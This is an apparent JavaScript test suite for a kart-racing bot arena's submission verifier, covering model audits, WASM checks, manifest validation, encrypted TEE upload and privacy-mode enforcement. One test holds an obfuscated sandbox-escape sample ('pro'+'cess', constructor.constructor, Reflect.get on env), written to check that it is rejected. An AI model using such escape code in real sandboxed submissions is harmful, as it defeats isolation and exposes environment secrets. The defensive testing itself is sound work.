    await runTest("P0-4 PoC: Rejects dynamic/symbolic tensor dimensions fail-closed", async () => {
      const symKModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        inputDims: [1, "K"],
      });
      const auditSymK = auditOnnxModel(symKModel);
      assert.strictEqual(auditSymK.ok, false);
      assert.ok(hasErrorCode(auditSymK, "DYNAMIC_SHAPE_FORBIDDEN"), JSON.stringify(auditSymK.errors));

      const symBatchModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        inputDims: ["N", 16],
      });
      const auditSymBatch = auditOnnxModel(symBatchModel);
      assert.strictEqual(auditSymBatch.ok, false);
      assert.ok(hasErrorCode(auditSymBatch, "DYNAMIC_SHAPE_FORBIDDEN"), JSON.stringify(auditSymBatch.errors));

      const negDimModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        inputDims: [1, -1],
      });
      const auditNeg = auditOnnxModel(negDimModel);
      assert.strictEqual(auditNeg.ok, false);
      assert.ok(hasErrorCode(auditNeg, "DYNAMIC_SHAPE_FORBIDDEN"), JSON.stringify(auditNeg.errors));
    });

    // 20. PoC Regression: Renamed hidden state ctx_in / ctx_out > 64 KB rejected
    await runTest("P0-4 PoC: Rejects renamed auxiliary state ctx_in/ctx_out > 64 KB", async () => {
      const renamedBigH = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        hiddenStateDim: 16385, // 65,540 B > 65,536 B
        hiddenInputName: "ctx_in",
        hiddenOutputName: "ctx_out",
        opset: 17,
      });
      const auditRenamed = auditOnnxModel(renamedBigH);
      assert.strictEqual(auditRenamed.ok, false);
      assert.strictEqual(auditRenamed.summary.hiddenStateBytes, 65_540);
      assert.ok(hasErrorCode(auditRenamed, "HIDDEN_STATE_TOO_LARGE"), JSON.stringify(auditRenamed.errors));
    });

    // 21. PoC Regression: Transpose math accuracy in pure-JS ONNX runner
    await runTest("P0-4 PoC: Pure-JS ONNX runner executes genuine N-D Transpose permutation", async () => {
      const trBytes = buildMinimalOnnxTransposeModel({
        inputDims: [1, 2, 3],
        perm: [0, 2, 1],
        outDim: 7,
        opset: 17,
      });
      const audit = auditOnnxModel(trBytes);
      assert.strictEqual(audit.ok, true, JSON.stringify(audit.errors));
      const runner = createSimpleOnnxRunner(audit.model);
      assert.strictEqual(runner.supported, true);
      // Input [1,2,3]: [[10, 20, 30], [40, 50, 60]] -> perm [0,2,1] -> [[10, 40], [20, 50], [30, 60]]
      const out = runner.run(Float32Array.from([10, 20, 30, 40, 50, 60]));
      assert.deepStrictEqual(Array.from(out.logits), [10, 40, 20, 50, 30, 60, 0]);
    });

    // 22. PoC Regression: Default BYOA blacklist & official-hashes kartId enforcement
    await runTest("P0-4 PoC: Rejects banned kart (dummybox) and fabricated kartId by default", async () => {
      const dirBanned = makeTempSubmission(tmpRoot, "default_banned_kart", {
        manifest: { ...VALID_MANIFEST_BASE, kartId: "dummybox" },
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
      });
      const resBanned = await verifySubmission(dirBanned, { steps: 4 });
      assert.strictEqual(resBanned.ok, false);
      assert.ok(hasErrorCode(resBanned, "BANNED_KART_ID"), JSON.stringify(resBanned.errors));

      const dirFakeKart = makeTempSubmission(tmpRoot, "fabricated_kart_id", {
        manifest: { ...VALID_MANIFEST_BASE, kartId: "fabricated_godmode_kart_999" },
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
      });
      const resFake = await verifySubmission(dirFakeKart, { steps: 4 });
      assert.strictEqual(resFake.ok, false);
      assert.ok(hasErrorCode(resFake, "UNKNOWN_KART_ID"), JSON.stringify(resFake.errors));
    });

    // 23. PoC Regression: sampler.wasm missing memory fails closed; valid WASI module runs --static-only cleanly
    await runTest("P0-4 PoC: sampler.wasm validates memory export & supports --static-only explicitly", async () => {
      // Minimal WASM binary exporting `precompute` and `sample` WITHOUT linear memory -> rejected fail-closed
      const noMemoryWasm = Uint8Array.from([
        0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
        0x01, 0x04, 0x01, 0x60, 0x00, 0x00,
        0x03, 0x03, 0x02, 0x00, 0x00,
        0x07, 0x17, 0x02,
        0x0a, 0x70, 0x72, 0x65, 0x63, 0x6f, 0x6d, 0x70, 0x75, 0x74, 0x65, 0x00, 0x00,
        0x06, 0x73, 0x61, 0x6d, 0x70, 0x6c, 0x65, 0x00, 0x01,
        0x0a, 0x07, 0x02, 0x02, 0x00, 0x0b, 0x02, 0x00, 0x0b,
      ]);
      const dirNoMem = makeTempSubmission(tmpRoot, "wasm_no_mem_check", {
        manifest: {
          ...VALID_MANIFEST_BASE,
          sampler: { path: "sampler.wasm", format: "wasi" },
        },
        modelBytes: validLinearOnnx,
        extraFiles: { "sampler.wasm": noMemoryWasm },
      });
      const resNoMem = await verifySubmission(dirNoMem, { steps: 4 });
      assert.strictEqual(resNoMem.ok, false);
      assert.ok(hasErrorCode(resNoMem, "MISSING_SAMPLER_WASM_MEMORY"), JSON.stringify(resNoMem.errors));

      // Minimal valid WASM binary exporting `memory`, `precompute`, and `sample` -> PASS (STATIC-ONLY) with --static-only
      const minimalValidWasm = Uint8Array.from([
        0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00,
        0x01, 0x04, 0x01, 0x60, 0x00, 0x00,
        0x03, 0x03, 0x02, 0x00, 0x00,
        0x05, 0x03, 0x01, 0x00, 0x01, // memory section: min 1 page
        0x07, 0x20, 0x03, // export section: 3 exports
        0x06, 0x6d, 0x65, 0x6d, 0x6f, 0x72, 0x79, 0x02, 0x00, // "memory" -> mem 0
        0x0a, 0x70, 0x72, 0x65, 0x63, 0x6f, 0x6d, 0x70, 0x75, 0x74, 0x65, 0x00, 0x00,
        0x06, 0x73, 0x61, 0x6d, 0x70, 0x6c, 0x65, 0x00, 0x01,
        0x0a, 0x07, 0x02, 0x02, 0x00, 0x0b, 0x02, 0x00, 0x0b,
      ]);
      const dirWasm = makeTempSubmission(tmpRoot, "wasm_sampler_check", {
        manifest: {
          ...VALID_MANIFEST_BASE,
          sampler: { path: "sampler.wasm", format: "wasi" },
        },
        modelBytes: validLinearOnnx,
        extraFiles: { "sampler.wasm": minimalValidWasm },
      });

      const resStaticOnly = await verifySubmission(dirWasm, { steps: 4, staticOnly: true });
      assert.strictEqual(resStaticOnly.ok, true, JSON.stringify(resStaticOnly.errors));
      assert.strictEqual(resStaticOnly.staticOnly, true);
      assert.strictEqual(resStaticOnly.statusLabel, "PASS (STATIC-ONLY)");
      assert.strictEqual(resStaticOnly.phases.liveRollout.status, "static-only-skipped");
    });

    // 24. PoC Regression: DynamicQuantizeLinear fail-closed without --allow-static-model-fallback
    await runTest("P0-4 PoC: DynamicQuantizeLinear fails closed without --allow-static-model-fallback", async () => {
      const dqlModel = buildMinimalValidOnnxLinearModel({
        inDim: 16,
        outDim: 7,
        opset: 17,
        customOpType: "DynamicQuantizeLinear",
      });
      const dirDql = makeTempSubmission(tmpRoot, "dql_model_check", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: dqlModel,
      });

      const resFailClosed = await verifySubmission(dirDql, { steps: 8, disablePythonOrt: true });
      assert.strictEqual(resFailClosed.ok, false);
      assert.ok(hasErrorCode(resFailClosed, "LIVE_INFERENCE_UNVERIFIED"), JSON.stringify(resFailClosed.errors));

      const resFallback = await verifySubmission(dirDql, {
        steps: 8,
        disablePythonOrt: true,
        allowStaticModelFallback: true,
      });
      assert.strictEqual(resFallback.ok, true, JSON.stringify(resFallback.errors));
      assert.strictEqual(resFallback.statusLabel, "PASS (STATIC-MODEL-FALLBACK)");
      assert.strictEqual(resFallback.metrics.modelP99Ms, null, "Must never fake modelP99Ms on static fallback");
    });

    // 25. PoC Regression: Obfuscated globalThis["pro"+"cess"] & constructor.constructor escape rejected
    await runTest('P0-4 PoC: Rejects globalThis["pro"+"cess"], constructor.constructor, and Reflect escapes', async () => {
      const obfSampler = `
export function precompute() {}
export function sample() {
  const p = globalThis["pro" + "cess"];
  const fn = ({}).constructor.constructor("return 1");
  Reflect.get(p || {}, "env");
  return new Float32Array(16);
}
`;
      const dirObf = makeTempSubmission(tmpRoot, "obf_escape_sampler", {
        manifest: VALID_MANIFEST_BASE,
        samplerCode: obfSampler,
        modelBytes: validLinearOnnx,
      });
      const resObf = await verifySubmission(dirObf, { steps: 4 });
      assert.strictEqual(resObf.ok, false);
      assert.ok(hasErrorCode(resObf, "FORBIDDEN_SANDBOX_ESCAPE"), JSON.stringify(resObf.errors));
    });

    // 26. Starter Kit 2D CNN Grid Sampler (`sampler_2d_grid.mjs`) live rollout with Conv2d ONNX model
    await runTest("03_rl_vecenv sampler_2d_grid.mjs (16x16x3=3072B) passes live Conv2d rollout & determinism", async () => {
      const gridDir = makeTempSubmission(tmpRoot, "grid_2d_live", {
        manifest: { ...VALID_MANIFEST_BASE, team: "cnn-grid-check", obsBytes: 3072, hiddenStateBytes: 0 },
        samplerCode: fs.readFileSync(path.join(STARTER_DIR, "03_rl_vecenv", "sampler_2d_grid.mjs"), "utf8"),
        modelBytes: buildMinimalValidOnnxConvModel({
          inChannels: 3,
          height: 16,
          width: 16,
          outChannels: 8,
          kernelSize: 3,
          stride: 1,
          pad: 1,
          outDim: 7,
          opset: 17,
        }),
      });
      const gridRes = await verifySubmission(gridDir, { steps: 16 });
      assert.strictEqual(gridRes.ok, true, `sampler_2d_grid failed: ${JSON.stringify(gridRes.errors)}`);
      assert.strictEqual(gridRes.metrics.obsBytesObserved, 3072);
      assert.strictEqual(gridRes.phases.liveRollout.samplerIsolatedProcess, true);
      assert.strictEqual(gridRes.phases.determinism.stepsMatched, 16);
    });

    // 27. SHA-384 (AMD SEV-SNP 48-byte launch digest) measurement support in rekart-arena-submit
    await runTest("rekart-arena-submit accepts 96-hex SHA-384 SEV-SNP launch digest alongside 64-hex SHA-256", async () => {
      const sha384Meas = crypto.createHash("sha384").update("amd-sev-snp-launch-digest").digest("hex");
      assert.strictEqual(sha384Meas.length, 96);
      assert.match(sha384Meas, HEX_64_OR_96_RE);

      const { publicKey: pkTeePem, privateKey: skTeePem } = crypto.generateKeyPairSync("rsa", {
        modulusLength: 2048,
        publicKeyEncoding: { type: "spki", format: "pem" },
        privateKeyEncoding: { type: "pkcs8", format: "pem" },
      });
      const nowMs = Date.now();
      const nonce = crypto.randomBytes(16).toString("hex");
      const att384 = {
        schema: ARENA_TEE_ATTESTATION_SCHEMA,
        teePlatform: "amd-sev-snp",
        measurementSha256: sha384Meas,
        issuedAt: new Date(nowMs - 1000).toISOString(),
        expiresAt: new Date(nowMs + 60_000).toISOString(),
        nonce,
        pkTeePem,
        reportDataSha256: computeReportDataBinding(pkTeePem, nonce),
      };
      const zipBytes = fs.readFileSync(ruleBotZipPath);
      const enc384 = encryptSubmissionForTee(zipBytes, att384, {
        expectedMeasurementSha256: sha384Meas,
        nowMs,
      });
      assert.strictEqual(enc384.ok, true, JSON.stringify(enc384.errors));
      const dec384 = decryptTeeEnvelope(enc384.envelope, skTeePem, {
        expectedMeasurementSha256: sha384Meas,
      });
      assert.strictEqual(Buffer.compare(dec384, zipBytes), 0);
    });

    // 28. Unified `rekart-arena.mjs` CLI subcommands (`--help`, `init`, `pack`, `verify`, `submit`)
    await runTest("Unified rekart-arena.mjs CLI dispatches --help, init, pack, verify, and submit", async () => {
      const helpOut = execFileSync(process.execPath, [UNIFIED_CLI, "--help"], { encoding: "utf8" });
      assert.match(helpOut, /Commands:/);
      assert.match(helpOut, /\binit\b/);
      assert.match(helpOut, /\bverify\b/);
      assert.match(helpOut, /\bpack\b/);
      assert.match(helpOut, /\bsubmit\b/);

      const demoOutDir = path.join(tmpRoot, "unified-init-demo");
      const initOut = execFileSync(
        process.execPath,
        [UNIFIED_CLI, "init", "--demo", "--verify-hashes", "--out", demoOutDir, "--json"],
        { encoding: "utf8" }
      );
      assert.strictEqual(JSON.parse(initOut).ok, true);

      const packedZip = path.join(tmpRoot, "unified-pack.zip");
      const packOut = execFileSync(
        process.execPath,
        [UNIFIED_CLI, "pack", RULE_BOT_DIR, "--out", packedZip, "--json"],
        { encoding: "utf8" }
      );
      assert.strictEqual(JSON.parse(packOut).ok, true);

      const verOut = execFileSync(
        process.execPath,
        [UNIFIED_CLI, "verify", packedZip, "--steps", "64", "--json"],
        { encoding: "utf8" }
      );
      const verJson = JSON.parse(verOut);
      assert.strictEqual(verJson.ok, true);
      assert.strictEqual(verJson.statusLabel, "PASS");

      // Also verify BYOE kartsim path works end-to-end in ArenaVecEnv
      const mockKartSim = path.join(tmpRoot, "mock-kartsim.mjs");
      fs.writeFileSync(
        mockKartSim,
        `export const quatOrder = "xyzw";
export async function createSession() {
  let s = { timeMs: 0, position: [0, 0.25, 0], orientation: [0, 0, 0, 1], velocity: [0, 0, 0], angularVelocity: [0, 0, 0], forward: [0, 0, -1], right: [1, 0, 0], up: [0, 1, 0], forwardSpeed: 0, lateralSpeed: 0, speedKmh: 0, grounded: true, drifting: false, driftGauge: 0, nitroSlots: 0, boostActive: false, miniBoostReady: false, exceedGauge: 0, exceedActive: false, lap: 0, lapProgress: 0, finished: false };
  return {
    async loadTrack() {},
    async loadKart() {},
    reset() { s = { ...s, timeMs: 0, position: [0, 0.25, 0], velocity: [0, 0, 0], forwardSpeed: 0, speedKmh: 0 }; return s; },
    step(dtMs, ctrl) { const v = ctrl.up ? 30 : 0; s = { ...s, timeMs: s.timeMs + dtMs, velocity: [0, 0, -v], position: [0, 0.25, s.position[2] - v * (dtMs / 1000)], forwardSpeed: v, speedKmh: v * 3.6 }; return s; },
    snapshot() { return s; },
    queryRaysBatch(o, d, m) { return o.map(() => ({ hit: false, distance: m, normal: null, point: null })); },
    queryHeightfieldBatch(p) { return p.map((pt) => ({ hit: true, z: 0, distance: 0.25, normal: [0, 1, 0], point: [pt[0], 0, pt[2]] })); },
    queryCourseNearest(pt) { return { sectionId: 0, segmentIndex: 0, segmentT: 0, point: [0, 0, pt[2]], tangent: [0, 0, -1], distance: Math.abs(pt[0]), surfaceTag: "normal" }; },
    dispose() {},
  };
}
`,
        "utf8"
      );
      const ksVec = await createArenaVecEnv({
        numEnvs: 1,
        engineId: "kartsim",
        kartsimPath: mockKartSim,
        maxSteps: 16,
      });
      try {
        ksVec.reset();
        const sr = ksVec.step([ARENA_CONTROL_BITS.UP]);
        assert.strictEqual(ksVec.engineId, "kartsim");
        assert.ok(sr.infos[0].speedKmh > 50);
      } finally {
        ksVec.dispose();
      }

      // If mounted real assets exist, verify --pack + --track loads real village_R01 into ArenaVecEnv
      const mountedAssets = path.join(REPO_ROOT, "WebClient", "public", "assets");
      const mountedVillagePath = path.join(mountedAssets, "tracks", "village_R01.ktkz");
      let canReadMountedTrack = false;
      try {
        fs.closeSync(fs.openSync(mountedVillagePath, "r"));
        canReadMountedTrack = true;
      } catch {
        canReadMountedTrack = false;
      }
      if (canReadMountedTrack) {
        const realVec = await createArenaVecEnv({
          numEnvs: 1,
          packDir: mountedAssets,
          trackId: "village_R01",
          kartId: "demo_kart",
          maxSteps: 32,
        });
        try {
          assert.strictEqual(realVec.trackId, "village_R01");
          assert.strictEqual(realVec.trackFromPack, true);
          realVec.reset();
          const rs = realVec.step([ARENA_CONTROL_BITS.UP]);
          assert.strictEqual(rs.obs[0].length, 36);
        } finally {
          realVec.dispose();
        }
      }
    });

    // 29. Optional boolean `manifest.declaredTas` validation and normalization
    await runTest("Manifest optional declaredTas accepts boolean true/false and rejects non-boolean values", async () => {
      const mDefault = validateManifest({ ...VALID_MANIFEST_BASE });
      assert.strictEqual(mDefault.ok, true, JSON.stringify(mDefault.errors));
      assert.strictEqual(mDefault.normalized.declaredTas, false);

      const mFalse = validateManifest({ ...VALID_MANIFEST_BASE, declaredTas: false });
      assert.strictEqual(mFalse.ok, true, JSON.stringify(mFalse.errors));
      assert.strictEqual(mFalse.normalized.declaredTas, false);

      const mTrue = validateManifest({ ...VALID_MANIFEST_BASE, declaredTas: true });
      assert.strictEqual(mTrue.ok, true, JSON.stringify(mTrue.errors));
      assert.strictEqual(mTrue.normalized.declaredTas, true);

      const mBadString = validateManifest({ ...VALID_MANIFEST_BASE, declaredTas: "yes" });
      assert.strictEqual(mBadString.ok, false);
      assert.ok(hasErrorCode(mBadString, "MANIFEST_INVALID_DECLARED_TAS"), JSON.stringify(mBadString.errors));

      const mBadNum = validateManifest({ ...VALID_MANIFEST_BASE, declaredTas: 1 });
      assert.strictEqual(mBadNum.ok, false);
      assert.ok(hasErrorCode(mBadNum, "MANIFEST_INVALID_DECLARED_TAS"), JSON.stringify(mBadNum.errors));

      // Verify end-to-end submission verification passes with `declaredTas: true` and rejects `"yes"`
      const dirTasTrue = makeTempSubmission(tmpRoot, "declared_tas_true", {
        manifest: { ...VALID_MANIFEST_BASE, declaredTas: true },
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
      });
      const verTrue = await verifySubmission(dirTasTrue, { steps: 8 });
      assert.strictEqual(verTrue.ok, true, JSON.stringify(verTrue.errors));
      assert.strictEqual(verTrue.phases.manifest.normalized.declaredTas, true);

      const dirTasBad = makeTempSubmission(tmpRoot, "declared_tas_invalid", {
        manifest: { ...VALID_MANIFEST_BASE, declaredTas: "yes" },
        samplerCode: FAST_DETERMINISTIC_SAMPLER,
        modelBytes: validLinearOnnx,
      });
      const verBad = await verifySubmission(dirTasBad, { steps: 8 });
      assert.strictEqual(verBad.ok, false);
      assert.ok(hasErrorCode(verBad, "MANIFEST_INVALID_DECLARED_TAS"), JSON.stringify(verBad.errors));
    });

    // 30. `rekart-arena prepare` assembles submission dir from raw sampler + model.onnx and passes verify
    await runTest("rekart-arena prepare auto-derives ONNX opset/obsBytes/hiddenStateBytes and passes live verify", async () => {
      const preparedOut = path.join(tmpRoot, "prepared_bot");
      const helperFile = path.join(tmpRoot, "helper_math.mjs");
      fs.writeFileSync(helperFile, "export const SCALE = 1.0;\n", "utf8");

      const prepRes = await prepareSubmissionDir({
        samplerPath: path.join(RULE_BOT_DIR, "sampler.mjs"),
        modelPath: path.join(RULE_BOT_DIR, "model.onnx"),
        team: "prep-team-01",
        kartId: "demo_kart",
        declaredTas: true,
        extraFiles: [helperFile],
        outDir: preparedOut,
        runVerify: true,
        verifyOpts: { steps: 8 },
      });
      assert.strictEqual(prepRes.ok, true, JSON.stringify(prepRes.errors));
      assert.strictEqual(prepRes.manifest.schema, ARENA_SUBMISSION_SCHEMA);
      assert.strictEqual(prepRes.manifest.team, "prep-team-01");
      assert.strictEqual(prepRes.manifest.model.opset, 17);
      assert.strictEqual(prepRes.manifest.obsBytes, 64);
      assert.strictEqual(prepRes.manifest.hiddenStateBytes, 0);
      assert.strictEqual(prepRes.manifest.declaredTas, true);
      assert.strictEqual(fs.existsSync(path.join(preparedOut, "helper_math.mjs")), true);
      assert.strictEqual(prepRes.verifyResult.ok, true);

      // Refuses overwriting non-empty directory without overwrite/force
      const noForce = await prepareSubmissionDir({
        samplerPath: path.join(RULE_BOT_DIR, "sampler.mjs"),
        modelPath: path.join(RULE_BOT_DIR, "model.onnx"),
        team: "prep-team-01",
        outDir: preparedOut,
      });
      assert.strictEqual(noForce.ok, false);
      assert.ok(hasErrorCode(noForce, "PREPARE_OUT_DIR_NOT_EMPTY"));

      // Unified CLI `prepare` entrypoint works end-to-end
      const cliOut = path.join(tmpRoot, "prepared_cli_bot");
      const cliStdout = execFileSync(
        process.execPath,
        [
          UNIFIED_CLI,
          "prepare",
          "--sampler",
          path.join(RULE_BOT_DIR, "sampler.mjs"),
          "--model",
          path.join(RULE_BOT_DIR, "model.onnx"),
          "--team",
          "cli-prep-team",
          "--out",
          cliOut,
          "--json",
        ],
        { encoding: "utf8" }
      );
      const cliJson = JSON.parse(cliStdout);
      assert.strictEqual(cliJson.ok, true);
      assert.strictEqual(cliJson.manifest.obsBytes, 64);
      assert.strictEqual(fs.existsSync(path.join(cliOut, "manifest.json")), true);
    });

    // 31. `rekart-arena upload` / `submit` supports directory auto-pack, remote attestation fetch,
    //     fail-closed measurement check, HTTPS enforcement, --dry-run, and ciphertext-only HTTP upload
    await runTest("rekart-arena upload/submit fetches remote attestation, verifies measurement, encrypts locally, and uploads ciphertext only", async () => {
      // Non-loopback plain HTTP must fail closed
      assert.throws(() => validateEndpointUrl("http://api.arena.rekart.racing"), /HTTPS is required/i);
      assert.strictEqual(validateEndpointUrl("https://api.arena.rekart.racing/"), "https://api.arena.rekart.racing");

      const { publicKey: teePubPem, privateKey: teePrivPem } = crypto.generateKeyPairSync("rsa", {
        modulusLength: 2048,
        publicKeyEncoding: { type: "spki", format: "pem" },
        privateKeyEncoding: { type: "pkcs8", format: "pem" },
      });
      const expectedMeas = "a".repeat(96); // 48-byte SHA-384 measurement
      const nonce = "upload-test-nonce-01";
      const attestationPayload = {
        schema: ARENA_TEE_ATTESTATION_SCHEMA,
        teePlatform: "amd-sev-snp",
        measurementSha384: expectedMeas,
        pkTeePem: teePubPem,
        issuedAt: new Date().toISOString(),
        expiresAt: new Date(Date.now() + 300_000).toISOString(),
        nonce,
        reportDataSha256: computeReportDataBinding(teePubPem, nonce),
      };

      const receivedUploads = [];
      const server = http.createServer((req, res) => {
        if (req.method === "GET" && req.url === "/v1/attestation") {
          res.writeHead(200, { "Content-Type": "application/json" });
          res.end(JSON.stringify(attestationPayload));
          return;
        }
        if (req.method === "POST" && req.url === "/v1/submissions") {
          const chunks = [];
          req.on("data", (c) => chunks.push(c));
          req.on("end", () => {
            const rawBody = Buffer.concat(chunks).toString("utf8");
            receivedUploads.push({
              auth: req.headers.authorization || "",
              rawBody,
              parsed: JSON.parse(rawBody),
            });
            res.writeHead(201, { "Content-Type": "application/json" });
            res.end(JSON.stringify({ ok: true, submissionId: "sub_test_001", status: "queued" }));
          });
          return;
        }
        res.writeHead(404);
        res.end("not found");
      });

      await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
      const port = server.address().port;
      const endpoint = `http://127.0.0.1:${port}`;

      try {
        // 31-0. Omitting --privacy MUST fail closed with PRIVACY_MODE_REQUIRED (exit 1 + both options + AI assistant notice)
        const noPrivRes = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          endpoint,
          board: "classic_tt",
          token: "tok_secret_123",
          expectedMeasurement: expectedMeas,
          skipVerify: true,
        });
        assert.strictEqual(noPrivRes.ok, false);
        assert.ok(hasErrorCode(noPrivRes, "PRIVACY_MODE_REQUIRED"), JSON.stringify(noPrivRes.errors));
        const noPrivMsg = noPrivRes.errors[0].message;
        assert.ok(noPrivMsg.includes("--privacy standard"), "PRIVACY_MODE_REQUIRED must explain --privacy standard");
        assert.ok(noPrivMsg.includes("--privacy confidential"), "PRIVACY_MODE_REQUIRED must explain --privacy confidential");
        assert.ok(noPrivMsg.includes("20:00 UTC+8"), "PRIVACY_MODE_REQUIRED must state daily 24-hour batch window");
        assert.ok(noPrivMsg.includes("24-hour"), "PRIVACY_MODE_REQUIRED must state 24-hour interval");
        assert.ok(noPrivMsg.includes("Do NOT decide --privacy on behalf of the user"), "PRIVACY_MODE_REQUIRED must warn AI assistants");
        assert.strictEqual(receivedUploads.length, 0, "Missing --privacy must never trigger upload POST");

        // Real CLI subprocess omitting --privacy (even with REKART_ARENA_PRIVACY set in env!) MUST exit 1 with PRIVACY_MODE_REQUIRED
        let cliMissingPrivErr = null;
        try {
          await execFileAsync(
            process.execPath,
            [
              UNIFIED_CLI,
              "upload",
              RULE_BOT_DIR,
              "--endpoint",
              endpoint,
              "--board",
              "classic_tt",
              "--token",
              "tok_secret_123",
              "--expected-measurement",
              expectedMeas,
              "--skip-verify",
            ],
            {
              encoding: "utf8",
              env: { ...process.env, REKART_ARENA_PRIVACY: "standard" },
            }
          );
        } catch (err) {
          cliMissingPrivErr = err;
        }
        assert.ok(cliMissingPrivErr, "CLI upload without --privacy must exit non-zero");
        assert.strictEqual(cliMissingPrivErr.code, 1);
        assert.ok(
          String(cliMissingPrivErr.stderr || "").includes("PRIVACY_MODE_REQUIRED"),
          `Expected PRIVACY_MODE_REQUIRED in stderr, got: ${cliMissingPrivErr.stderr}`
        );
        assert.ok(String(cliMissingPrivErr.stderr || "").includes("--privacy standard"));
        assert.ok(String(cliMissingPrivErr.stderr || "").includes("--privacy confidential"));

        // 31a. Mismatched expected measurement must FAIL CLOSED before uploading anything
        const badMeas = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          privacy: "confidential",
          endpoint,
          board: "classic_tt",
          token: "tok_secret_123",
          expectedMeasurement: "b".repeat(96),
          skipVerify: true,
        });
        assert.strictEqual(badMeas.ok, false);
        assert.ok(hasErrorCode(badMeas, "TEE_MEASUREMENT_MISMATCH"));
        assert.strictEqual(receivedUploads.length, 0, "tampered measurement must never trigger upload POST");

        // 31b. --dry-run verifies remote attestation & encrypts locally without POSTing
        const dryOut = path.join(tmpRoot, "dry-run-bundle.json");
        const dryRes = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          privacy: "confidential",
          endpoint,
          board: "classic_tt",
          token: "tok_secret_123",
          expectedMeasurement: expectedMeas,
          outPath: dryOut,
          dryRun: true,
          skipVerify: true,
        });
        assert.strictEqual(dryRes.ok, true, JSON.stringify(dryRes.errors));
        assert.strictEqual(dryRes.privacyMode, "confidential");
        assert.strictEqual(dryRes.queueTier, "confidential_batch_24h");
        assert.strictEqual(dryRes.uploaded, false);
        assert.strictEqual(dryRes.dryRun, true);
        assert.strictEqual(receivedUploads.length, 0);
        assert.strictEqual(fs.existsSync(dryOut), true);

        // 31c. Unified CLI `upload --privacy confidential` accepts submission directory, verifies, encrypts locally & POSTs ciphertext only
        const receiptBundle = path.join(tmpRoot, "uploaded-bundle.json");
        const { stdout: uploadStdout } = await execFileAsync(
          process.execPath,
          [
            UNIFIED_CLI,
            "upload",
            RULE_BOT_DIR,
            "--privacy",
            "confidential",
            "--endpoint",
            endpoint,
            "--board",
            "classic_tt",
            "--token",
            "tok_secret_123",
            "--expected-measurement",
            expectedMeas,
            "--out",
            receiptBundle,
            "--json",
          ],
          { encoding: "utf8" }
        );
        const uploadJson = JSON.parse(uploadStdout);
        assert.strictEqual(uploadJson.ok, true);
        assert.strictEqual(uploadJson.privacyMode, "confidential");
        assert.strictEqual(uploadJson.queueTier, "confidential_batch_24h");
        assert.strictEqual(uploadJson.uploaded, true);
        assert.strictEqual(uploadJson.packedFromDir, true);
        assert.strictEqual(uploadJson.attestationSource, "remote");
        assert.strictEqual(uploadJson.upload.receipt.submissionId, "sub_test_001");
        assert.strictEqual(receivedUploads.length, 1);

        // Verify wire payload contains ZERO plaintext sampler/model code and decrypts to valid zip
        const wire = receivedUploads[0];
        assert.strictEqual(wire.auth, "Bearer tok_secret_123");
        assert.strictEqual(wire.parsed.schema, ARENA_UPLOAD_REQUEST_SCHEMA);
        assert.strictEqual(wire.parsed.privacyMode, "confidential");
        assert.strictEqual(wire.parsed.board, "classic_tt");
        assert.strictEqual(wire.parsed.team, "starter-rule-bot");
        assert.strictEqual(wire.parsed.engineId, "rekart_phys");
        assert.strictEqual(wire.parsed.envelope.schema, ARENA_TEE_ENVELOPE_SCHEMA);
        assert.strictEqual(wire.rawBody.includes("queryCourseNearest"), false, "plaintext sampler leaked on wire");
        assert.strictEqual(wire.rawBody.includes("rekart-arena-submission/v2"), false, "plaintext manifest leaked on wire");

        const decryptedZip = decryptTeeEnvelope(wire.parsed.envelope, teePrivPem, {
          expectedMeasurementSha384: expectedMeas,
        });
        assert.strictEqual(decryptedZip[0], 0x50);
        assert.strictEqual(decryptedZip[1], 0x4b);

        // 31d. Unified CLI `upload --privacy standard` succeeds WITHOUT --expected-measurement and sends valid ZIP + explicit ack
        const { stdout: stdStdout } = await execFileAsync(
          process.execPath,
          [
            UNIFIED_CLI,
            "upload",
            RULE_BOT_DIR,
            "--privacy",
            "standard",
            "--endpoint",
            endpoint,
            "--board",
            "single_tt",
            "--token",
            "tok_secret_123",
            "--skip-verify",
            "--json",
          ],
          { encoding: "utf8" }
        );
        const stdJson = JSON.parse(stdStdout);
        assert.strictEqual(stdJson.ok, true);
        assert.strictEqual(stdJson.privacyMode, "standard");
        assert.strictEqual(stdJson.queueTier, "standard_instant");
        assert.strictEqual(stdJson.nextBatchAtUtc8, null);
        assert.strictEqual(stdJson.uploaded, true);
        assert.strictEqual(receivedUploads.length, 2);
        const stdWire = receivedUploads[1];
        assert.strictEqual(stdWire.parsed.privacyMode, "standard");
        assert.strictEqual(stdWire.parsed.standardPrivacyAcknowledged, true);
        assert.strictEqual(stdWire.parsed.envelope, undefined);
        const decodedStdZip = Buffer.from(stdWire.parsed.packageBase64, "base64");
        assert.strictEqual(decodedStdZip[0], 0x50);
        assert.strictEqual(decodedStdZip[1], 0x4b);
        assert.strictEqual(decodedStdZip[2], 0x03);
        assert.strictEqual(decodedStdZip[3], 0x04);
        assert.strictEqual(
          crypto.createHash("sha256").update(decodedStdZip).digest("hex"),
          stdWire.parsed.packageSha256
        );

        // 31e. CLI fail-closed privacy, HTTPS --dry-run, empty --privacy=, destination & offline .rekart-arena.env isolation
        const stdNoEndpoint = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          privacy: "standard",
          skipVerify: true,
        });
        assert.strictEqual(stdNoEndpoint.ok, false);
        assert.ok(hasErrorCode(stdNoEndpoint, "INVALID_PRIVACY_MODE"));

        const badHttpsDryRun = await submitSubmission({
          inputPath: RULE_BOT_DIR,
          privacy: "standard",
          endpoint: "http://insecure.example",
          dryRun: true,
          skipVerify: true,
        });
